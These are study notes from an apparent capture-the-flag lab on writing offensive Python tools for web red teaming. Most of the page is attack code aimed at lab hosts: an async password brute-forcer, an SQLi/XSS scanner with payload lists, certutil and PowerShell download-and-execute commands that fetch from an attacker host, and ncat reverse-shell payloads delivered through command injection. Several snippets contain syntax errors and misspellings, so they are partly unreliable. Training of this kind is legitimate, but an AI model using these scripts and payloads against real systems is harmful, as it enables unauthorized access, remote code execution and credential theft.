---
title: "Custom Tooling Using Python"
date: 2026-12-04
weight: 6
---


## 1. Introduction
- Creating own custom tooling is critically important for web application redteaming, as you rarely find a tool or plugin that will do exactly what you need. This then calls for you to develop custom tooling! In this room we will showcase different ways you can approach this problem.

## 2. Using a Coding Language for Custom Tooling
- When you go up against a web application during red team, relying solely on existing tools may always be sufficient, while there are many open-source and commercial options available, they may not fully align with the specific needs of your engagement. Furthermore, most of these tools have already been signed, meaning the likelihood of detectin is quite high. Creating custom tooling allows you to:
    - Tailor functionality to your specific needs
    - Automate exploit and create automated workflows to perform repetitive tasks
    - Bypass detection mechanisms
    - Modify existing exploits and tools to suit your exact needs.

- coding is the ultimate form of this. It allows you to either create something entirely from scratch or build new tool from the existing parts.

### 2.1 To script or Not to script
- When selecting a language for building custom tools, one of the primary consideratins is whether to use a scripting language or a compiled language. While it is good to be able to do both, it is worth considering which is best for your current situation given their advantages and trade-offs.

| Decision Factor | Scripting Languages (Python, Ruby, JS) | Compiled Languages (Go, C++, .Net) |
|-----------------|----------------------------------------|------------------------------------|
| speed of development | fast development and testing as code is immediately interpreted and executed | slower development due to compilation requirements |
| Performance | generally slower as interpretation only happens at runtime | faster execution as it can be compiled and optimised into machine code |
| Ease of Use |  Easier to craet and modify on the fly | More complex to modify and stricter syntax complexitieis | 
| Portabiility | While it can be executed cross-platform, it realies on the specific platform having the interpreter available | while it usually creates platform specific builds, the compiled version can often execute using only the natively available software on the target system |
| Detection and Evasion | Can be easily obfuscated but may trigger AV or EDR due to signuatres in the scripting patterns | More difficult to analyse and can be leveraged to bypass detection machanisms |
| OS interfacing | Good for automation and scripting interactions with other tools | provided lower-level access to system resources |

### 2.2 Choosing the Right language
- different coding languages have unique stregths and weaknesses when creating custom tooling and exploits. Let's took at the comparison.

| Language | Type | Key Features | Advantages | Disadvantages |
|----------|------|---------------|-------------|-------------|
| Python | Scripting | Extensive libraries and dynamic typing | Easy to learn and allows for fast prototyping | slower executioni and often easily detected by AVs or EDRs |
| Javascript | scripting | Browser based and easy to perform threading | Useful for web-bsed exploits and widely supported in the web applications | it is not suitable for low level system tasks and has has detection rate |
| Go | compiled | statically types and provides efficient concurrency support | fast executing and easy cross-compilation | created larger binary sizes and has-fewer security specific libraries currently |
| .net (C#) | compiled | windows focused and integrates well with the system APIs | good for windows exploitation and has easy obfuscation techniques | Limited cross-platform compatibiilty and requires the .Net runtime |
| C++ | compiled | high performance and allows for direct memory manipulation | very fast execution and grants low-level system access, which is great for creating stealthy tools | complex synttx and is harder to debug |



### 2.3 Popular Python
- Among these options, Python remains one of the most widely used languages for building custom security tools and exploits. Some of the main reasons for its popularity are:

    - It allows for fast prototyping and development.
    - Python has an extensive library list for things like networking, web interaction, and automation.
    - Python's simple syntax makes it easy to develop and modify tools quickly.
    - Python scripts can run on any operating system with the Python interpreter installed. Using libraries such as py2exe, you could even create a compiled binary of your Python code to execute on Windows systems that do not have the Python interpreter.
    - Given Python's popularity, there is large community support for it, making it easy to modify it using existing tools.



## 3. Developing Brute force tool
- Now we have understood the importance of Python for custom tooling, let's explore how we can develop a brute-forcing tool to bypass authentication. Brute force attacks involve trying multiple username-password combinations until the correct credentials are found. While these attacks are commonly mitigated by rate limiting and account lockout mechanisms, they still remain an easy-to-do job for hackers.


### 3.1 Practical
- Task is to bypass the authentication mechanism and get access to the main dashboard of target website.
- Suppose we discover that the username is admin and the password is a 4-digit numeric value from the system logs or the frontend.
- A more viable approach is to use Python to automate the brute-force attack and try to attempt all possible 4-digit passwords.
- What if we could automate multiple requests simultaneously for even faster execution? using the httpx library.

```python
import asyncio
import httpx

username = "admin"

async def send_post(client, semaphore, url, payload):
    # Lock, ensures only N requests run simulataneosly
    async with semaphore:
        try:
            response = await client.post(url, data=payload)
            return payload, response
        except httpx.HTTPError:
            return payload, None
            

async def main():
    url = "http://python.thm/labs/lab1/index.php"
    
    # list of payloads
    payloads = [
        {"username": username, "password": str(i).zfill(4) }
        for i in range(10000)
    ]

    # limit to 20 concurrent requests so server doesnt rate limit you.
    semaphore = asyncio.Semaphore(20)

    # reuse the single client with a reasonable timout
    async with httpx.AsyncClient() as client:
        tasks = [
            asyncio.create_task(send_post(client, semaphore, url, p))
            for p in payloads
        ]

        # check responses as soon as each one arrives
        for completed_task in asyncio.as_completed(tasks):
            payload, response = await completed_task


            if "Invalid" not in response.text:
                print(f"[+] Found valid credentials: {username}:{payload.get('password')}")
                break
            else:
                print(f"[-] Attempted: {payload.get('password')}")
            

        # cancel all remaining tasks that havent finished
        for task in tasks:
            if not task.done():
                task.cancel()
        await asyncio.gather(*tasks, return_exceptions=True)

    

asyncio.run(main())
```

- Can you attempt to log in as Mark, whose password follows a specific pattern? His password consists of the first three characters as digits (000-999) followed by a single uppercase letter (A-Z). What is the flag value?
```python
# replace below varaible in above script
username = "Mark"

# list of payloads
payloads = [
    {"username": username, "password": f"{num:03d}{letter}" }
    for num, letter in itertools.product(range(1000), string.ascii_uppercase)
]
```





## 4. Developing a Vulnerability Scanner
- Now that we have explored how python can automate bruteforce attacks. Let's move on to another important aspect of web security testing, which is vulnerability scanning.
- Web apps contain various flaws that can exploited to gain unauthorized access, extract sensitive information, or even gain RCE. In this task, we will create a web scanner that will try one server-side vulnerability, SQLi and on client side vulnerability, XSS.

### 4.1 Practical
- Now, we will write code to prepare our vulnerability scanner, but first visit the page http://python.thm/labs/lab2/greetings.php?id=2.

- As discussed earlier in this task, our code will focus on detecting two common vulnerabilities, `SQLi` and `XSS`. 
    - For SQLi, our logic is simple; we will try different payloads, such as `', UNION SELECT 1,2,3 --, --,` etc., and then check the response for error messages like "`SQL syntax error", "Unknown column", or "MySQL server error"`. If any of these errors appear, it indicates a potential SQL injection vulnerability.
    - Similarly, for XSS, we will inject payloads like `<script>alert("Hacked")</script>` and check if the same payload is reflected in the response without being sanitised. The application may be vulnerable to XSS attacks if it appears as is.

```python
import requests
import re
import threading

url = "http://python.thm/labs/lab2/greetings.php?id="
payloads = {
    "SQLi": ["'", "' OR '1'='1", "\" OR \"1\"=\"1", "'; --", "' UNION SELECT 1,2,3 --"]
    "XSS": ["<script>alert('XSS')</script>", "'><img src=x onerror=alert('XSS')>"]
}

sqli_errors = [
    "SQL syntax","SQLite3::query():", "MySQL server", "syntax error", "Unclosed quotation mark", "near 'SELECT'",
    "Unknown column", "Warning: mysql_fetch", "Fatal error"
]

def scan_payload(vuln_type, payload):
    response = requests.get(url, params={"id", payload})
    content = response.text.lower()

    if vuln_type == "SQLi" and any(error.lower() in content for error in sqli_errors):
        print(f"[+] Potential SQL injection detected with payload: {payload}")
    elif vuln_type == "XSS" and payload.lower() in content:
        print(f"[+] Potential XSS detected with payload: {payload}")


threads = []
for vuln, tests in payloads.items():
    for payload in tests:
        t = threading.Thread(target=scan_payload, args=(vuln, payload))
        threads.append(t)
        t.start()

# wait for all threads to finish
for t in threads:
    t.join()
```

## 5. Exploit Development using python
- Python is one of the most widely used languages for exploit development due to its flexibility and powerfull libraries. Python is often used to automate exploitation tasks such as:  
    - Identifying and exploiting injection vulnerabilities (eg: SQLi, SSTI)
     Exploiting Remote Code EXecution
     - Automating post exploitation 
- Once an RCE vulnerability is identified, we can execute various commands for reconnaissnce, privilege escation, and lateral movement. Here are common commnads used in the windows:
```powershell
# downloads the malicious executable
certutil -urlcache -f http://attacker.thm/shell.exe shell.exe

# exectute the remote payload
powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://attacker.thm/shell.ps1)"
```

- Exploit for getting the reverse shell:
```python
import requests

# Target URL
TARGET_URL = "http://python.thm/labs/lab3/execute.php?cmd="

# Reverse shell payload (Change ATTACKBOX_IP)
payload = "ncat ATTACKBOX_IP 4444 -e /bin/bash"

print("[+] Sending reverse shell payload...")
requests.get(TARGET_URL + payload)
```

## 6. Automating Session management
- When automating attacks against web applications, managing session persistence is crucial Many we application rely on session based authentication, where a session cookie is assigned after login and must be sent with every request. Instead of manually handling session cookies, python's `requests.Session()` calss automates cookie management, allowing an exploit to:
    - Avoid manual login steps when testing a target
    - Manintining persistence even if the session expires
    - Help developers reproduce the exploit by automating complex interactions


```python
import requests 

# create session
session = requests.Session()

# log in and maintain the sessino automaticaly
login = "http://python.thm/labs/lab4/login.php"
credentials = {"username": "admin", "password": "password123"}

response = session.post{login_url, data=credentials}

if "Welcom" in the response.text:
    print("[+] long succesfull, session cookies are stoed automatically")
else:
    print("[-] login failed")

```
- Instead of sending credentials with every request, we can log in once, store the session, and use it for future interactions.
- After logging in, the session object remembers authentication cookies, allowing us to send authenticated requests without manually handling cookies.

- The following script combines session automation, command injection, and privilege escalation.

```python

import requests

LOGIN_URL = "http://python.thm/labs/lab4/login.php"
EXECUTE_URL = "http://python.thm/labs/lab4/dashboard.php"
USERNAME = "admin"
PASSWORD = "password123"

def authenticate():
    session = requests.Session()
    response = session.post(LOGIN_URL, data={"username": USERNAME, "password": PASSWORD})

    if "Welcom" in response.text:
        print("[+] Authentication sucessfull")
        return session
    return None

def execute_command(session, command):
    response = session.post(EXECUTE_URL, data={"cmd": command})
    if "Session expired" in response.text:
        print("[-] SEssion expired! Re-authenticating..")
        session = authenticat()
    
    print(f"[+] Output:\n{response.text}")

def get_reverse_shell(session, attacker_ip, attacker_port):
    payload = f"ncat {attacker_ip} {attacker_port} -e /bin/bash"
    execute_command(session, payload)

session = authenticate()
if session:
    execute_command(session, "whoami")
    get_reverse_shell(session, "attacker_ip", 4444)

```















































